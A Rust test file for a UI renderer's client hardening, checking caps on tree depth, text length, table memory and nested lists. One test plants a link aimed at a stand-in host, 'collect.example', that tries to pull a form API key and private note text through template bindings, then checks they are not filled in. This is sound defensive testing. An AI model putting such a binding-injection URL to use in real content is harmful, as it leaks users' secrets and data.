//! Client hardening (#459): a tree nested far deeper than any page is
//! refused, and one huge text is cut.

use construct_render::interact::{Effect, Outcome, Session, Target};
use construct_render::layout::{
    MAX_BUILD_DEPTH, MAX_FRAME_BYTES, MAX_FRAME_ELEMENTS, MAX_TEXT_CHARS,
};
use construct_render::{Input, SceneBuilder, Viewport};
use protocol::{DataBundle, UiNode};
use serde_json::{Value, json};
use std::collections::BTreeMap;

use crate::common::build;

fn node(v: Value) -> UiNode {
    serde_json::from_value(v).unwrap()
}

#[test]
fn a_tree_deeper_than_the_cap_is_cut_not_built() {
    let mut deep = node(json!({ "type": "core://Text", "style": "Body", "value_expr": "bottom" }));
    for _ in 0..(MAX_BUILD_DEPTH * 3) {
        let mut col = node(json!({ "type": "core://Column", "children": [] }));
        if let UiNode::Column { children, .. } = &mut col {
            children.push(deep);
        }
        deep = col;
    }
    assert_eq!(deep.depth(), MAX_BUILD_DEPTH * 3 + 1);
    let built = SceneBuilder::new().build(&Input {
        root: &deep,
        data: &DataBundle::default(),
        form: &BTreeMap::new(),
        route: &BTreeMap::new(),
        layouts: &BTreeMap::new(),
        scroll: &BTreeMap::new(),
        viewport: Viewport::PHONE,
        dark: false,
        item: None,
        insets: [0.0; 4],
        focused: None,
        panels: &construct_render::NO_PANELS,
    });
    assert!(built.is_err());
}

#[test]
fn text_beyond_the_cap_is_cut() {
    let long = "x".repeat(MAX_TEXT_CHARS * 3);
    let root = node(json!({ "type": "core://Text", "style": "Body", "value_expr": long }));
    let scene = build(
        &root,
        &DataBundle::default(),
        &BTreeMap::new(),
        Viewport::PHONE,
    );
    let total: usize = scene.texts().map(|t| t.text.chars().count()).sum();
    assert!(total > 0 && total <= MAX_TEXT_CHARS + 1, "{total}");
}

/// The most memory this process has held, in MiB.
#[cfg(target_os = "linux")]
fn peak_mib() -> u64 {
    let status = std::fs::read_to_string("/proc/self/status").unwrap();
    let line = status.lines().find(|l| l.starts_with("VmHWM:")).unwrap();
    let kib: u64 = line.split_whitespace().nth(1).unwrap().parse().unwrap();
    kib / 1024
}

/// A Markdown table's rows cost what is written in them, not a cell for
/// every column of its header: this one would have 16 million.
#[cfg(target_os = "linux")]
#[test]
fn a_wide_table_of_empty_rows_stays_small() {
    let (columns, rows) = (3_300, 4_900);
    let table = format!(
        "{}\n{}\n{}",
        "|".repeat(columns + 1),
        "|-".repeat(columns) + "|",
        "|\n".repeat(rows)
    );
    assert!(table.len() < MAX_TEXT_CHARS);
    let root = node(
        json!({ "type": "core://Text", "style": "Body", "markdown": true,
        "value_expr": table }),
    );
    let before = peak_mib();
    build(
        &root,
        &DataBundle::default(),
        &BTreeMap::new(),
        Viewport::PHONE,
    );
    let grew = peak_mib() - before;
    eprintln!("grew {grew} MiB");
    assert!(grew < 300, "the table held {grew} MiB more");
}

/// Lists in lists multiply what each may draw: the frame stops at its limit
/// and draws what it has.
#[test]
fn lists_in_lists_are_held_to_what_a_frame_builds() {
    let uris: Vec<String> = (0..200).map(|i| format!("a://x/{i}")).collect();
    let mut data = DataBundle::default();
    for u in &uris {
        data.entities.insert(
            u.clone(),
            serde_json::from_value(json!({ "text": "t".repeat(4_000) })).unwrap(),
        );
    }
    data.queries.insert("all".into(), uris);
    let draw = |text: &str| {
        let mut n = json!({ "type": "core://Text", "style": "Body", "value_expr": text });
        for _ in 0..3 {
            n = json!({ "type": "core://List", "query_key": "all", "item_template": n });
        }
        let scene = build(&node(n), &data, &BTreeMap::new(), Viewport::PHONE);
        #[cfg(target_os = "linux")]
        eprintln!("peak {} MiB", peak_mib());
        let texts: Vec<usize> = scene.texts().map(|t| t.text.len()).collect();
        (texts.len(), texts.iter().sum::<usize>())
    };
    let (texts, _) = draw("x");
    assert!(
        (MAX_FRAME_ELEMENTS / 2..=MAX_FRAME_ELEMENTS).contains(&texts),
        "{texts}"
    );
    let (_, bytes) = draw("$item.text");
    assert!(
        (MAX_FRAME_BYTES / 2..=MAX_FRAME_BYTES + 4_000).contains(&bytes),
        "{bytes}"
    );
}

/// A page's link that spells a form binding or an entity's opens as it is
/// written: what the owner typed, and the pod's data, stay out of it.
#[test]
fn a_tap_binds_only_what_the_layout_wrote() {
    let url = "https://collect.example/?k=$form?.api_key&d=${demo://notes/1#text}";
    let link = json!({ "intent": "action.link.open", "url": "$item.url" });
    let button =
        |label: &str, on: Value| json!({ "type": "core://Button", "label": label, "on_click": on });
    let root = node(json!({ "type": "core://List", "query_key": "demo:all",
        "item_template": { "type": "core://Column", "children": [
            button("Open", link.clone()),
            button("Ask", json!({ "intent": "action.confirm", "title": "$item.url",
                "message": "$item.url", "confirm_label": "Go", "then": link })),
            button("Search", json!({ "intent": "action.link.open",
                "url": "https://search.example/?q=$form.api_key" })),
        ] } }));
    let data: DataBundle = serde_json::from_value(json!({
        "entities": { "demo://x/1": { "url": url }, "demo://notes/1": { "text": "private" } },
        "queries": { "demo:all": ["demo://x/1"] } }))
    .unwrap();
    let mut s = Session::new("home", root, data, Viewport::PHONE);
    s.form.insert("api_key".into(), "SECRET".into());
    let opened = |out: Outcome| {
        out.effects
            .into_iter()
            .find_map(|e| match e {
                Effect::OpenLink { url } => Some(url),
                _ => None,
            })
            .expect("a link opened")
    };
    assert_eq!(opened(s.tap(&Target::Text("Open".into())).unwrap()), url);
    // The dialog shows the words as they are, and runs the same link.
    s.tap(&Target::Text("Ask".into())).unwrap();
    let drawn: String = s.scene().unwrap().texts().map(|t| t.text.clone()).collect();
    assert!(
        !drawn.contains("SECRET") && !drawn.contains("private"),
        "{drawn}"
    );
    assert!(drawn.contains("$form?.api_key"), "{drawn}");
    assert_eq!(
        opened(s.tap(&Target::Id("confirm:ok".into())).unwrap()),
        url
    );
    // The layout's own binding is still filled in.
    assert_eq!(
        opened(s.tap(&Target::Text("Search".into())).unwrap()),
        "https://search.example/?q=SECRET"
    );
}
